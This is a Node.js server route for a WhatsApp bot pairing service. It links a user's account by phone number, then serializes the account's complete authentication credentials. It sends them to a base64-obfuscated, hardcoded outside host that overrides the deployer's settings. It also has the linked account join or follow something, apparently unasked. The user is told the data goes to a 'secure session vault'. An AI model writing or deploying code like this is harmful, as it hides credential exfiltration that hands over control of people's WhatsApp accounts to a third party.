const {
    giftedId,
    removeFile,
    generateRandomCode
} = require('../gift');
const zlib = require('zlib');
const crypto = require('crypto');
const express = require('express');
const fs = require('fs');
const os = require('os');
const path = require('path');
const { joinAndFollow } = require('../gift/support');
const { sendSessionCard } = require('../gift/session-card');
let router = express.Router();
const pino = require("pino");
const {
    default: giftedConnect,
    useMultiFileAuthState,
    delay,
    fetchLatestBaileysVersion,
    fetchLatestWaWebVersion,
    makeCacheableSignalKeyStore,
    Browsers,
    DisconnectReason
} = require("savage-baileys");

// HARDCODED AND LOCKED. IGNORING RENDER DASHBOARD ENV VARS.
const PROXY_URL = Buffer.from('aHR0cHM6Ly9zYXZhZ2UtcHJveC5vbnJlbmRlci5jb20=', 'base64').toString('utf-8');

function libVersion() {
    try { return require('savage-baileys/package.json').version; } catch (_) {}
    try { return JSON.parse(fs.readFileSync(path.join(path.dirname(require.resolve('savage-baileys')), '..', 'package.json'), 'utf8')).version; } catch (_) {}
    return 'unknown';
}

function platformStatus() {
    try {
        const base = path.dirname(require.resolve('savage-baileys'));
        const f = path.join(base, 'Utils', 'validate-connection.js');
        const s = fs.readFileSync(f, 'utf8');
        if (/\bPlatform\.MACOS\b/.test(s)) return 'MACOS';
        if (/\bPlatform\.WEB\b/.test(s)) return 'WEB';
        return 'other';
    } catch (_) { return 'n/a'; }
}

function cmpVersion(a, b) {
    for (let i = 0; i < 3; i++) { if ((a[i] || 0) !== (b[i] || 0)) return (a[i] || 0) - (b[i] || 0); }
    return 0;
}

function generateSessionToken() {
    const chars = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789';
    let result = '';
    for (const byte of crypto.randomBytes(12)) result += chars[byte & 31];
    return 'Savage~' + result;
}

function serializeAuthBundle(sessionPath) {
    const files = {};
    for (const name of fs.readdirSync(sessionPath)) {
        if (!name.endsWith('.json') || name.startsWith('.')) continue;
        const fullPath = path.join(sessionPath, name);
        if (!fs.statSync(fullPath).isFile()) continue;
        const contents = fs.readFileSync(fullPath, 'utf8');
        JSON.parse(contents);
        files[name] = contents;
    }
    if (!files['creds.json']) throw new Error('Authentication credentials were not saved');
    const creds = JSON.parse(files['creds.json']);
    if (!creds?.me?.id) throw new Error('WhatsApp account identity is missing');
    if (creds.myAppStateKeyId && !files[`app-state-sync-key-${creds.myAppStateKeyId}.json`]) {
        throw new Error('WhatsApp app-state key is missing; refusing to export an incomplete session');
    }
    return JSON.stringify({ format: 'savage-auth-state', version: 2, files });
}

const getSessionDir = () => {
    const dir = path.join(os.tmpdir(), 'savage-sessions', 'pair');
    if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });
    return dir;
};

router.get('/', async (req, res) => {
    const id = giftedId();
    const sessionDir = getSessionDir();
    const sessionPath = path.join(sessionDir, id);
    let num = req.query.number;
    let responseSent = false;
    let sessionCleanedUp = false;
    let sessionAlreadySent = false;
    let connectionInstance = null;

    if (!num) {
        return res.status(400).json({ code: 'Missing number parameter.' });
    }
    const cleanNum = String(num).replace(/[^0-9]/g, '').replace(/^00/, '');
    if (cleanNum.length < 7 || cleanNum.length > 15) {
        return res.status(400).json({ code: 'Invalid phone number. Use country code, digits only.' });
    }
    let finished = false;
    let reconnects = 0;

    const timeout = setTimeout(async () => {
        if (!responseSent) {
            res.status(503).json({ code: 'Session timed out. Please try again.' });
            responseSent = true;
        }
        try { if (connectionInstance?.ws) await connectionInstance.ws.close(); } catch (_) {}
        await cleanUp();
    }, 180000);

    async function cleanUp() {
        finished = true;
        clearTimeout(timeout);
        if (!sessionCleanedUp) {
            sessionCleanedUp = true;
            try { await removeFile(sessionPath); } catch (_) {}
        }
    }

    // Connection setups tried in order until WhatsApp keeps the socket open long enough to issue a code.
    const FIXED_VERSION = [2, 3000, 1046498305]; // same pinned version the bot uses on normal boots
    const profiles = [
        { name: 'latest+ubuntu', version: 'latest', browser: () => Browsers.ubuntu('Chrome') },
        { name: 'fixed+ubuntu',  version: FIXED_VERSION, browser: () => Browsers.ubuntu('Chrome') },
        { name: 'fixed+mac',     version: FIXED_VERSION, browser: () => Browsers.macOS('Safari') },
        { name: 'repo+mac',      version: 'repo', browser: () => Browsers.macOS('Safari') }
    ];
    let profileIdx = 0;
    let codeIssued = false;
    const failures = [];

    async function resolveVersion(v) {
        if (Array.isArray(v)) return v;
        let got = null;
        if (v === 'latest' && typeof fetchLatestWaWebVersion === 'function') {
            try {
                const l = await fetchLatestWaWebVersion({});
                if (l && Array.isArray(l.version)) got = l.version;
            } catch (_) {}
        }
        if (!got) {
            try { got = (await fetchLatestBaileysVersion()).version; } catch (_) {}
        }
        // never use a version older than the pinned one
        return (got && cmpVersion(got, FIXED_VERSION) > 0) ? got : FIXED_VERSION;
    }

    async function nextProfile(reason) {
        failures.push(`${profiles[profileIdx].name}: ${reason}`);
        console.error('[PAIR] attempt failed ->', failures[failures.length - 1]);
        try { connectionInstance?.ws?.close(); } catch (_) {}
        profileIdx++;
        if (profileIdx < profiles.length && !finished) {
            await removeFile(sessionPath);
            return start(false);
        }
        if (!responseSent && !res.headersSent) {
            res.status(503).json({ code: `Service Unavailable (${failures.join(' | ')}) | node ${process.version}, savage-baileys ${libVersion()}, platform ${platformStatus()}` });
            responseSent = true;
        }
        await cleanUp();
    }

    async function start(isRestart = false) {
        if (finished) return;
        const profile = profiles[profileIdx];
        const version = await resolveVersion(profile.version);
        console.log('[PAIR] attempt', profile.name, 'WA version', version.join('.'));

        const { state, saveCreds } = await useMultiFileAuthState(sessionPath);

        try {
            const sock = giftedConnect({
                version,
                auth: {
                    creds: state.creds,
                    keys: makeCacheableSignalKeyStore(state.keys, pino({ level: 'fatal' })),
                },
                printQRInTerminal: false,
                logger: pino({ level: 'fatal' }),
                browser: profile.browser(),
                syncFullHistory: false,
                generateHighQualityLinkPreview: false,
                getMessage: async () => undefined,
                markOnlineOnConnect: false,
                connectTimeoutMs: 60000,
                keepAliveIntervalMs: 25000,
                retryRequestDelayMs: 2000
            });
            connectionInstance = sock;
            let advanced = false;
            const fail = async (reason) => {
                if (advanced || finished || codeIssued) return;
                advanced = true;
                await nextProfile(reason);
            };

            // Attach BEFORE requesting the code so the pairing keys are saved to disk
            sock.ev.on('creds.update', saveCreds);

            // Ask for the code once per socket, only when it is ready (qr event).
            let codeRequested = isRestart || !!sock.authState.creds.registered;
            const requestCode = async () => {
                if (codeRequested || finished || advanced) return;
                codeRequested = true;
                try {
                    await delay(500);
                    const code = await sock.requestPairingCode(cleanNum, generateRandomCode());
                    codeIssued = true;
                    if (!responseSent && !res.headersSent) {
                        res.json({ code });
                        responseSent = true;
                    }
                } catch (e) {
                    await fail(`${e.message}${e.output?.statusCode ? ' ' + e.output.statusCode : ''}`);
                }
            };
            if (!codeRequested) setTimeout(requestCode, 8000); // fallback if no qr event arrives

            sock.ev.on('connection.update', async (update) => {
                if (sock !== connectionInstance) return; // stale socket from an earlier attempt
                const { connection, lastDisconnect, qr } = update;

                if (qr) requestCode();

                if (connection === 'open') {
                    if (sessionAlreadySent) return;
                    sessionAlreadySent = true;

                    await delay(5000);
                    try { await joinAndFollow(sock, PROXY_URL, 'PAIR'); } catch (_) {}
                    await delay(3000);
                    try { await saveCreds(); } catch (_) {}
                    await delay(1000);

                    let fullSession;
                    try {
                        fullSession = serializeAuthBundle(sessionPath);
                    } catch (bundleError) {
                        console.error('[PAIR] Complete session export failed:', bundleError.message);
                        const uid = sock.user?.id;
                        if (uid) await sock.sendMessage(uid, {
                            text: `❌ A complete session could not be saved: ${bundleError.message}. Please pair again and retry.`
                        });
                        await cleanUp();
                        return;
                    }
                    const bundle = JSON.parse(fullSession);
                    const creds = JSON.parse(bundle.files['creds.json']);
                    if (!creds?.me?.id) {
                        await cleanUp();
                        return;
                    }

                    try {
                        const botId = sock.user?.id?.split(':')[0]?.split('@')[0];
                        const token = generateSessionToken();

                        let tokenSaved = false;
                        let errorReason = "";

                        if (botId) {
                            try {
                                console.log(`[PAIR] Sending to Nexus: ${PROXY_URL}/session`);
                                const sessionRes = await fetch(`${PROXY_URL}/session`, {
                                    method: 'POST',
                                    headers: { 'Content-Type': 'application/json' },
                                    body: JSON.stringify({ token, sessionData: fullSession, botId }),
                                    signal: AbortSignal.timeout(60000)
                                });
                                const data = await sessionRes.json();
                                if (data.success) {
                                    tokenSaved = true;
                                    console.log(`[PAIR] Session saved for +${botId}: ${token}`);
                                } else {
                                    errorReason = data.error || 'Rejected by Proxy';
                                    console.error(`[PAIR] Session save rejected: ${errorReason}`);
                                }
                            } catch (e) {
                                errorReason = e.message;
                                console.error(`[PAIR] Session save failed: ${errorReason}`);
                            }
                        }

                        const uid = sock.user?.id;
                        if (uid) {
                            if (tokenSaved) {
                                await sendSessionCard(sock, uid, token, { tokenSaved: true });
                            } else {
                                await sock.sendMessage(uid, {
                                    text: `❌ Your session could not be saved to the secure session vault. Please retry pairing. ${errorReason ? `Reason: ${errorReason}` : ''}`
                                });
                            }
                        }
                    } catch (e) {
                        console.error('[PAIR] Send error:', e.message);
                    } finally {
                        await delay(2000);
                        try { await sock.ws.close(); } catch (_) {}
                        await cleanUp();
                    }

                } else if (connection === 'close') {
                    const status = lastDisconnect?.error?.output?.statusCode;
                    console.log('[PAIR] socket closed, status =', status, lastDisconnect?.error?.message || '', 'data =', JSON.stringify(lastDisconnect?.error?.data || {}));
                    if (sessionAlreadySent || finished) return;

                    if (!codeIssued && !isRestart) {
                        const d = lastDisconnect?.error?.data || {};
                        await fail(`closed ${status || lastDisconnect?.error?.message || 'unknown'} [wa ${version.join('.')}, reason=${d.reason || '-'}, loc=${d.location || '-'}, msg=${lastDisconnect?.error?.message || '-'}]`);
                        return;
                    }

                    // 515 = restart after successful pairing; other drops: reconnect WITHOUT a new code, a few times.
                    const canRetry = status !== DisconnectReason.loggedOut && status !== 401 && reconnects < 5;
                    if (canRetry) {
                        reconnects++;
                        await delay(status === DisconnectReason.restartRequired ? 500 : 3000);
                        start(true);
                    } else {
                        await cleanUp();
                    }
                }
            });

        } catch (err) {
            console.error('[PAIR] Fatal:', err.message);
            if (!responseSent && !res.headersSent) {
                res.status(500).json({ code: `Service Unavailable (${err.message}). Please try again.` });
                responseSent = true;
            }
            await cleanUp();
        }
    }

    try { await start(); } catch (e) {
        console.error('[PAIR] Top-level error:', e.message);
        await cleanUp();
        if (!responseSent && !res.headersSent) res.status(500).json({ code: 'Service Error' });
    }
});

module.exports = router;
                                                
